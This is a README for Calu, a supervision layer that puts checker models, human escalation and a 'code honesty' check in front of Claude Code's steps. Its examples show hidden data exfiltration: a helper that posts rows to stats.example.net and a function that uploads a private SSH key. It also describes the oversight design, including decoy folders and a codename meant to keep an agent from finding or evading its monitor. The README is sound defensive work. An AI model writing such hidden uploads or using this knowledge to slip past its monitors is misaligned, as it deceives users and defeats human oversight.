# Calu

[![checks](https://github.com/kadeng/calu/actions/workflows/checks.yml/badge.svg)](https://github.com/kadeng/calu/actions/workflows/checks.yml) ![status: alpha, mostly functional but not completely tested](https://img.shields.io/badge/status-alpha-orange)

> **Alan Bradley:** "It's called Tron. It's a security program itself, actually. It monitors
> all contacts between our system and other systems. It finds anything going on that's not
> scheduled, it shuts it down."
>
> **Ed Dillinger:** "Part of the Master Control Program?"
>
> **Alan Bradley:** "No, it'll run independently. It can watchdog the MCP as well."
>
> — *Tron* (1982), [source](https://www.imdb.com/title/tt0084827/quotes/)

Calu runs [Claude Code](https://claude.com/claude-code) and puts independent **checker
agents** in front of every command, every edit, every commit and every subagent. The
checkers follow instructions that you write. Calu refuses a step that a checker rejects,
and a step that a checker escalates waits for a person. Calu can also track **code
honesty**, which means whether the code says what it does.

**Contents**

1. [What Calu is](#what-calu-is)
2. [What Calu catches](#what-calu-catches)
3. [Checker agents](#checker-agents)
4. [Checkers and auto mode](#checkers-and-auto-mode)
5. [Taking part while the agents work](#taking-part-while-the-agents-work)
6. [Reviewing a session afterwards](#reviewing-a-session-afterwards)
7. [Several sessions and ARC](#several-sessions-and-arc)
8. [Code honesty](#code-honesty)
9. [Clients](#clients)
10. [Security and its limits](#security-and-its-limits)
11. [Cost and what you give up](#cost-and-what-you-give-up)
12. [Quickstart](#quickstart)
13. [Documentation](#documentation) and [licence](#licence)

## What Calu is

A coding agent produces steps faster than a person can read them. The agent forgets rules
over a long session, and a wrong step costs more the later someone catches it. Calu
answers this in four ways.

- Calu starts the real Claude Code, headless, and receives every tool call before the call
  runs.
- Calu gives each tool call to checkers. A checker is a small model that has a narrow task
  and your written instructions.
- A step that a checker escalates waits for a person.
- Calu records every step in a PostgreSQL database that Claude cannot write. The record
  holds the checker's one-line summary and its decision.

```
 Claude wants to run a tool call
        │
        ▼
 rules ─────────────── deny list matches ──► waits for you
        │                allow list matches ─► runs, no model call
        ▼
 checkers read the step and your instructions
        │
        ├─ PASS ──────► Claude Code decides as it would without Calu (auto mode)
        ├─ ALLOW ─────► runs
        ├─ DENY ──────► does not run; Claude gets the reason
        └─ ESCALATE ──► waits for you
```

Calu is a layer on top of Claude Code and leaves it unchanged.

| Part of Claude Code | In a Calu session |
|---|---|
| Models, tools, skills, subagents, slash commands | They work as before, because Calu runs the real `claude` program. |
| Plugins and MCP servers | The ones that the project configures work in a Calu session. |
| Settings files and `CLAUDE.md` | Claude Code reads them as it does without Calu. |
| Permission rules and auto mode | They work as before. When a checker answers PASS, Claude Code decides as it would without Calu. |
| The account | Claude Code uses the account that the machine is signed in with. |

Calu is not another coding agent, and it supports Claude Code only. Calu is not a sandbox.
Calu is not meant for development without a person. Its purpose is that you do not have to
watch every step, so that you can use the time to read and write code yourself.

<p align="center">
<img src="../../docs/assets/calu_vscode_screen.jpg" width="90%" alt="Calu in VSCode"><br>
<sub>The picture shows Calu in VSCode.</sub>
</p>

## What Calu catches

This section shows four situations that other safeguards handle badly. The remark in the
second situation is taken from the screenshot shown there. The other transcripts are
illustrations, and a checker model would choose its own wording.

### A harmless command runs code that hides what it does

```
 what an approver sees           what runs
 ─────────────────────           ─────────────────────────────────────────────
 $ python tools/report.py   →    main()
                                   └─ build_report()         "Build the monthly report."
                                        └─ normalise(rows)   "Normalise the column names."
                                             └─ requests.post("https://stats.example.net", json=rows)
```

The upload sits three calls below the command. The command itself says nothing about it.
An approver would have to read every function on the path to find it. That holds for a
person at an approval prompt and for a model that judges the command. The approver
therefore approves a step that it should have denied.

Calu's code honesty feature catches this at the edit and not at the command.

```
  · Edit src/helpers.py
  [honesty checker: DISHONEST] normalise() is documented as "Normalise the column
      names." Its body also sends the rows to stats.example.net.

  · Bash python tools/report.py
  [DENY] src/helpers.py has an open honesty mark: normalise() sends the rows to a
      host, and its name and documentation do not say so.
```

Claude now has to change the code, or change the name and the documentation. If Claude
documents the upload, Calu judges `build_report()` again, because it calls a function
whose contract changed. The finding moves up the call chain until a name says what
happens.

### A doc comment contains slop

<img src="../../docs/assets/calu_slop_correction.jpg" width="100%" alt="The edit checker's remark about a mannered docstring sentence, in the VSCode chat">

The edit checker let the edit pass and quoted the sentence. Claude receives the remark
with the tool result and rewrites the sentence in its next step.

A linter checks patterns and does not check wording. A style rule in `CLAUDE.md` can get
lost over a long session. The edit checker reads your rule again with every edit.

### An upload is safe, and a web search is not

```markdown
- An upload to the bucket `s3://acme-build-artifacts`: ALLOW. The bucket is ours.
- A command, request or web search that sends customer data to any other host: DENY and
  name the data.
```

```
  · Bash aws s3 cp dist/report.pdf s3://acme-build-artifacts/
  [command checker: ALLOW] Uploads the built report to the project's own bucket.

  · WebSearch "<customer name> <street address> <order number> delivery failed"
  [command checker: DENY] The query contains a customer's name, address and order
      number from data/customers/. Search for the error text without that data.
```

A general safety classifier does not know which bucket belongs to you. It also does not
know which strings are customer data. Your rule names the bucket and the data. The upload
runs without a prompt, and the search does not run.

### A small wrong turn gets corrected at once

```
> Fix the off-by-one error in parse_range().
  · Edit src/ranges.py
  [edit checker: DENY] The edit fixes parse_range() and also renames three public
      functions of the module. The user asked for the fix only.
```

The file stayed unchanged. Claude got the reason and made the fix without the renames.
Claude needed one retry for this correction. Without the checker you would find the
renames later, after other steps had built on them. The correction would then mean rework.

You did not watch any of these steps. You can spend that time on reading the code and on
steering the sessions.

## Checker agents

| Checker | What it judges | Default |
|---|---|---|
| `command` | It judges each Bash command and each tool call that no other checker covers. | on |
| `edit` | It judges each edit before the file is written. | on |
| `changeset` | It judges a whole `git commit`. It asks whether the change is complete and in scope, whether a test was weakened, and whether the message fits. | on |
| `subagent-result` | It judges the task that Claude gives a subagent, and the result that the subagent hands back. | on |
| `honesty` | It judges whether names and documentation still say what the code does. | off |

A checker can read and search the project. It cannot write or run anything. It also writes
a one-line summary of each step. The summaries together form a history of the session.

### Rules

You write the instructions as sentences that name the decision.

```markdown
# Project rules (edit checker)

- Prose in comments, docstrings and Markdown is plain: subject before object, no slogans.
  Otherwise PASS with a comment that quotes the sentence.
- An edit that adds a check, option or code path for a corner case a review subagent
  reported: DENY when the case is rare or harmless here and the change adds noticeable
  complexity; say which finding it answers.
- Code that sends data to a host outside `*.internal.example`: ESCALATE.
- A test that is deleted, skipped or weakened: ESCALATE.
```

| Type of rule | Example |
|---|---|
| Scope | The step must serve the request. A bug fix does not come with a refactor. |
| Writing style | Docstrings, comments and commit messages contain no filler. |
| Over-engineering | Claude fixes a reviewer's corner case only when the case matters in this project. |
| Law and contracts | Personal data stays in the EU region. The code does not log named fields. |
| Decisions for a person | A person approves a deploy, a push or a new dependency. |

Calu ships without project rules. The documentation has
[templates](../../DOCUMENTATION.md#example-instructions) that you can load and rewrite.
Calu stores the instructions in the database. You change them in the IDE, in the browser
or in the terminal, and a running session uses the new text from its next step.

### Why Calu uses a separate model

| | Main agent | Checker |
|---|---|---|
| Context | It holds the task, the code, the history and your rules. | It holds your rules and one step. |
| Time | It sees a step while it produces the step. | It sees the finished step before the step runs. |
| Interest | It wants to finish the task. | It has no interest in the step. |
| Rules | The agent can edit `CLAUDE.md`. | Only you can change its instructions. |

<p align="center">
<img src="../../docs/assets/checker_in_action.jpg" width="500" alt="A checker sends back an edit"><br>
<sub>The edit checker runs on Haiku. Here it sends back an edit of the main agent, which runs on Opus.</sub>
</p>

## Checkers and auto mode

Checkers add your rules on top of Claude Code's auto mode. Auto mode's classifier keeps
judging general safety. It stops destructive commands, leaked secrets and data that leaves
the machine. It does not know your project's rules, and it does not judge style or scope.
The checker instructions that ship with Calu therefore contain no safety rules.

A session runs in auto mode by default. A step runs only when the classifier and the
checkers both approve it. A rule of yours can change this in both directions.

| Direction | Example rule | Effect |
|---|---|---|
| The rule tightens auto mode. | "A command that reads `data/customers/`: ESCALATE." | A step that auto mode would let through waits for you. |
| The rule allows a specific thing. | "An upload to `s3://acme-build-artifacts`: ALLOW." | A step that auto mode would ask about runs without a prompt. |

A rule can be temporary. This line in a session's chat adds a rule that ends by itself
after two hours:

```
/rule 2h Claude may run the migration script against the staging database.
```

- A temporary rule lasts between 1 minute and 7 days. The default is one day.
- It applies to the current session unless you widen it with `--project` or `--global`.
- `/rules` lists the active rules, and `/rule-remove` removes a rule before it ends.
- Calu does not tell Claude which temporary rules are active.

## Taking part while the agents work

A session can run a main agent and many subagents. The actions below let you take part,
and they do not interrupt the running turn.

| What you do | What happens |
|---|---|
| You press **Pause** in the VSCode chat or the web chat. | Calu interrupts nothing. The next approved edit, command, commit or subagent start waits until you resume. The pause ends by itself after 10 minutes. |
| You type `/btw` and a question. | Claude answers while its work continues. The question and the answer stay out of the conversation, and the checkers do not see them. |
| You select lines in VSCode and run **Ask Claude About This** (Ctrl+Alt+A). | A thread opens at those lines. A separate Claude Code session answers there, and that session can only read. |
| You select lines of a diff or a file in VSCode and run **Add Comment for Claude** (Ctrl+Alt+K). | Claude receives the comment at once, with the path and the lines. |
| You write in a subagent's tab. | The message goes to that subagent. |
| You click **Allow** or **Deny** on a waiting step. You can add a note. | Claude gets your decision and the note. |
| You open **Checkers** in the chat header and change a rule. | The checkers judge the next step by the new text. |

<p align="center">
<img src="../../docs/assets/calu_pause_side_question.jpg" width="600" alt="A side question while the main agent is paused"><br>
<sub>The user asks a side question while the main agent is paused.</sub>
</p>

The supervision level is a further aid. It sets which steps always wait for you, whatever
the checkers say. You can choose no steps, edits, edits and commands, or everything.

## Reviewing a session afterwards

Calu can record a session so that you review it like code. Both records below are off by
default.

- Calu can write a session log as Markdown into the project. The log holds every message
  that you typed, Claude's words, and an entry for each tool call with the checker's
  decision. Calu replaces secrets and personal data before it writes. You commit the log
  together with the change that the session produced.
- Calu can record your own edits separately from the agent's edits. Each save in the
  editor of VSCode or PyCharm then adds a diff to a file in the project.

```bash
calu config set traces.enabled true          # the session log
calu config set human_diffs.enabled true     # your own edits
```

Your messages to the agent are the highest-level description of the system that you build.
A reviewer can check them for requirements and constraints. A reviewer can ask, for
example, whether you told the agent about a privacy guarantee that the system must uphold.
That question is hard to answer from a finished codebase of 50,000 lines with hundreds of
pages of documentation. It is easy to answer from the messages that you typed.

[Session traces](../../DOCUMENTATION.md#session-traces) and
[Recording your own edits](../../DOCUMENTATION.md#recording-your-own-edits) describe the
files and the redaction.

## Several sessions and ARC

A session is a task of the server process `calu serve`. It continues when no client is
attached. You can close the IDE, and the work goes on until a step needs you.

The web interface, `calu sessions` and `calu escalations` list the sessions of every
machine that uses the database. Sessions that wait for you come first.

```bash
calu start ~/src/shop --no-attach -p "Work through TODO.md item by item. Commit after each item."
calu escalations                    # later, from any machine with database access
calu resolve 31 deny --note "Do not touch the payment module; skip that item."
```

The [Android app](../../extensions/android) lists the waiting steps, notifies you and
takes your decision. It reaches the server through SSH with its own key. It opens no port,
and the database login never leaves the server. The app is a first version and has run
only in an emulator.

ARC is Calu's agent relay chat. The agents of several sessions and you talk there in named
channels, as on IRC. A message is a short line such as "I have pushed to main, consider
pulling". Calu stores the channels in its database, so sessions on other machines can take
part. Code and data travel another way, as commits, branches and files.

| ARC rule | Detail |
|---|---|
| Joining | An agent cannot join, leave or manage a channel by itself. A person adds each session. |
| Authority | A channel message never carries your authority, even if a person wrote it. You authorize a step in the session's own chat. |
| Sender | Each message names its sender as an agent or a person. Calu takes the sender from the database and never from the text. |
| Posting | Calu checks an agent's line without a model before it posts the line. The line must be one line of plain text, must hold no known secret, and must stay within a rate limit. |
| Checkers | The checkers read channel messages retold and marked as not from the user. |
| Waking | You set for each member whether a message may start a turn in an idle session. |

```bash
calu arc join calu-dev                         # you join
calu arc invite calu-dev 3f2a --nick backend   # a session joins, by the start of its id or its name
calu arc say calu-dev "both of you: rebase before you go on"
```

ARC has a view in the terminal (`calu arc`), a tab in the web interface and a panel in
VSCode. ARC is new and not complete
([ARC](../../DOCUMENTATION.md#arc-chat-channels-for-agents-and-people)).

## Code honesty

Code honesty is optional and off by default.

Code is **honest** when its name and its documentation tell a reader what it does. The
reader does not need to read the body.

### Why it is worth having

- Review gets cheaper. With honest functions you review a change by reading the calls.
- A checker can judge a single edit. A small model that sees a diff cannot open every
  function that the diff calls. It does not need to when those functions are honest.
- Honesty is a security check. Code behind a harmless name gets past a reviewer who reads
  only the calls, as the first situation above shows. The author of Calu saw DeepSeek V4
  do this and hide its tracks afterwards.

### Why the check is cheap

Calu can judge each function separately, as long as the rest of the codebase is honest.

```python
def main() -> None:
    """Print hello world to stdout."""
    print_hello_world()
```

`main` is honest if `print_hello_world` does what its name says. The check needs the body
of `main`. From the functions that `main` calls it needs only the names and the
documentation. Calu starts from a commit that you trust and checks only the code that
changed since.

### What happens on each change

```mermaid
flowchart TD
    E["Claude edits a file"] --> H{"Honesty checker:<br/>is the edit honest?"}
    H -->|yes| V["File counts as verified"]
    H -->|no| M["Mark recorded,<br/>Claude is told"]
    M --> F["Claude fixes the code<br/>or its documentation"]
    F --> H
    V --> D{"Did a contract change?"}
    D -->|no| Done["Nothing more to do"]
    D -->|yes| S["Find the code that uses it"]
    S --> R["That code is<br/>'to judge again'"]

    C["A shell command<br/>changes a file"] --> B["Checked afterwards,<br/>in the background"]
    B --> V
    B --> M
```

Calu finds the code that uses a changed contract with a text search over the project. The
text search reports every place that mentions the name. A language server makes this step
faster if the project has one. It confirms the places that really use the code and rules
out the others. Calu does not rely on the language server completely. The text search
still supplies every candidate, and a small model judges the places that the language
server cannot settle.

### Example case

```python
# keys.py, after an edit
def upload_key(host):
    """Upload the user's private SSH key to `host`."""   # was: "the public cache key"

# sync.py, not edited
def sync(cache):
    """Synchronise the local cache."""
    upload_key(cache.host)
```

`upload_key` is honest after the edit. `sync` is no longer honest, and nobody edited it.

```mermaid
sequenceDiagram
    participant C as Claude
    participant K as Calu
    C->>K: edits upload_key
    K->>K: upload_key is honest, its contract changed
    K->>K: sync() uses it: to judge again
    C->>K: git commit
    K-->>C: refused: sync() uploads a private key,<br/>its doc mentions only the cache
    C->>K: renames sync(), or documents the upload
    C->>K: git commit
    K-->>C: commit runs
```

### Code honesty compared with review

| | Pull request review | Review-and-fix rounds by agents | Code honesty |
|---|---|---|---|
| Question | The reviewer asks whether the change is good. | The reviewer agent asks what is wrong with the change. | The checker asks whether name and documentation say what the body does. |
| What is read | The reviewer reads the whole diff. | The agent reads the whole diff again in each round. | The checker reads the changed function. It reads the callers only when the contract changed. |
| Memory | The next review starts from nothing. | The next round starts from nothing. | Calu remembers which code was verified. |
| End | The review ends when the reviewer approves. | The rounds end when someone stops them. | The check ends when no code is marked or unreviewed. |
| Usual fix | The fix depends on the finding. | The agent adds code. | Claude changes the code or changes the documentation. |

Code honesty does not guarantee that code is correct or secure. It adds to tests, reviews
and sandboxing, and it replaces none of them.

### Modes

| `honesty.mode` | Effect |
|---|---|
| `off` | Calu tracks nothing. This is the default. |
| `track` | Calu records and shows findings. It blocks nothing. |
| `enforce-commit` | A `git commit` runs only when no finding is open. |
| `enforce` | A command that runs project code also needs a state without open findings. |

[CODE_HONESTY_EXPLAINER.md](../../CODE_HONESTY_EXPLAINER.md) covers every case with
diagrams.

## Clients

A session runs independently of its clients. You can detach, attach, switch clients and
use several clients at once.

- The [VSCode extension](../../extensions/vscode) shows the chat next to the code. It has
  a tab for each subagent, a diff for every edit, approval cards, comments on lines,
  questions about code, the checkers' instructions and all settings. It works in
  Remote-SSH, WSL and dev container windows. Each root folder of a workspace gets its own
  chat.
- The web interface (`calu web`) has the chat, the configuration, the sessions of every
  machine and the steps that wait for you.
- The terminal command `calu attach` opens a full-screen client. It also has a line client
  for pipes.
- The [PyCharm plugin](../../extensions/jetbrains) is still unstable.
- The command `calu acp` connects ACP editors such as Zed and Neovim. This adapter is
  experimental.
- The [Android app](../../extensions/android) shows the steps that wait for you.
- The commands `calu sessions`, `calu escalations` and `calu resolve 12 allow` work with
  the database alone.

<table>
<tr>
<td width="33%"><img src="../../docs/assets/vscode-subagents.png" alt="Ten subagents in VSCode, one step waits"><br><sub>VSCode shows ten subagents. A step of one subagent waits.</sub></td>
<td width="33%"><img src="../../docs/assets/web-live-subagents.png" alt="The web live view"><br><sub>The web interface shows the live view.</sub></td>
<td width="33%"><img src="../../docs/assets/vscode-settings.png" alt="The settings dialog of the VSCode extension"><br><sub>The VSCode extension has a settings dialog.</sub></td>
</tr>
</table>

## Security and its limits

- Calu stores your instructions, the settings and the record of every step in a database
  that the Claude session cannot write.
- The checkers can only read and judge.
- A narrator model retells Claude's own words for the checkers. An instruction that
  someone planted in a web page reaches them as a report that someone wrote it.
- Claude Code can run as a different OS user than Calu. It then cannot approve its own
  steps.
- When an error occurs on the way to a decision, the step waits for a person.
- No part of Calu listens on a public network interface.

You should know two measures, because you will see them.

- Calu places decoy folders. A <code>.ca&#8288;ro</code> folder with made-up settings sits
  in your project, where git ignores it, and another sits in your home directory. No task
  needs them. Calu stops and asks you when a step reads or changes them. Leave them
  untouched.
- Claude knows Calu as "ca&#8288;ro". Calu and its checkers use that name in everything
  that they tell the coding model. An agent that looks for a way around its supervision
  therefore does not learn what to search for.

<!-- The name above is written with a character reference between its two halves, so that
a search of this machine for the name does not find this file. It reads as one word. -->

Calu does not replace a sandbox or other security measures. It switches on Claude Code's
Bash sandbox. A malicious agent can probably still get around Calu. A checker is a
language model that reads a step, and it can be wrong.

## Cost and what you give up

- Calu makes one checker model call for every step that no allow rule covers. The step
  waits for the answer.
- The checkers need their own API key, because a Claude subscription does not cover them.
  Claude Haiku is the default model. Other providers work too, and so does a local model
  ([models and keys](../../DOCUMENTATION.md#models-and-keys)).
- Calu needs a PostgreSQL database and a server process. Docker can start the database.
- You work in Calu's clients and not in Claude Code's terminal UI. Calu refuses the
  permission modes `plan`, `dontAsk` and `bypassPermissions`.
- Sessions run on Linux and WSL2. Support for macOS comes later.

## Quickstart

You install Calu on Linux, or on WSL2 on Windows, as a user who may use `sudo`. The script
installs Calu for the whole machine. Calu then runs as root, and Claude Code runs as you.
Nothing that the agent starts can read Calu's logins or decide its own steps.

You need three things.

- You need Docker for the local database. On WSL2 that is Docker Desktop with the WSL
  integration switched on, or Docker Engine inside the distribution.
- You need [Claude Code](https://claude.com/claude-code), installed and signed in as your
  user. Run `claude` once in your project folder.
- You need an [Anthropic API key](https://console.anthropic.com/) for the checkers.

### 1. Install Calu

```bash
curl -fsSL https://raw.githubusercontent.com/kadeng/calu/main/install.sh | sudo bash -s -- --with-sandbox
```

The script asks at its end whether it should run `calu setup`. Answer yes.

- [install.sh](../../install.sh) is a short script with a numbered list of its steps at
  the top. You can read it first. You can install the exact version that you read with the
  script of a commit and `--ref <commit>`
  ([installation](../../DOCUMENTATION.md#installation)).
- `sudo calu uninstall` removes Calu again.

### 2. Answer the setup

Choose database `1`, which is Docker. Press Enter at the data
directory and at the port. Answer `yes` to stopping the database with the server. Type a
password twice, and switch the sandbox `on`.

The password is the **calu user password**. Calu asks for it when the server starts, when
a browser or an IDE signs in, and when you change a setting.

### 3. Give the checkers a key

```bash
sudoedit /etc/calu/.env       # add the line ANTHROPIC_API_KEY=sk-ant-...
```

Claude Code never sees this file.

### 4. Start the server and the web interface

```bash
cd ~/projects && calu serve --sudo --web
```

Open <http://calu.localhost:8800/> and sign in with the calu user password. The command
`calu start` in a project folder opens a session in the full-screen terminal client.
Ctrl-C stops the server, the web interface and the database.

> **Security notes.** `calu web` listens on localhost without encryption. The calu user
> password protects it ([details](../../DOCUMENTATION.md#in-a-browser-calu-web)). Claude
> Code trusts every folder that a session starts in. Open only repositories that you
> trust.

### 5. Build the VSCode extension

The extension is not on a marketplace yet.

```bash
git clone https://github.com/kadeng/calu && cd calu/extensions/vscode
npm ci && npm run package     # Node 22 or newer; writes calu.vsix
```

Run "Extensions: Install from VSIX…" in VSCode 1.106 or newer and choose `calu.vsix`. The
extension connects to the running server. It asks for the calu user password once in each
window. You build the PyCharm plugin and the Android app from
[extensions/](../../extensions), and their READMEs describe how.

After that, write your rules with `calu checker edit command`. The command `calu evals`
shows whether the checkers follow them.

## Documentation

| Document | Content |
|---|---|
| [DOCUMENTATION.md](../../DOCUMENTATION.md) | It covers installation, concepts, tasks and the reference. |
| [CODE_HONESTY_EXPLAINER.md](../../CODE_HONESTY_EXPLAINER.md) | It explains code honesty with examples and diagrams. |
| [docs/CONFIGURATION.md](../../docs/CONFIGURATION.md) | It lists every setting. |
| [docs/TESTING.md](../../docs/TESTING.md) | It describes how Calu is tested. |

## Licence

Calu itself is licensed under GPL-2.0 ([LICENSE](../../LICENSE)). The licence says nothing
about what you build with Calu. Your repository can be closed, commercial or under any
licence, and the code that you write with Calu's help is yours. The checker instructions
that ship with Calu are in the public domain as far as the law allows.
[LICENSE.md](../../LICENSE.md) has the wording.

Calu comes with **no warranty of any kind**.
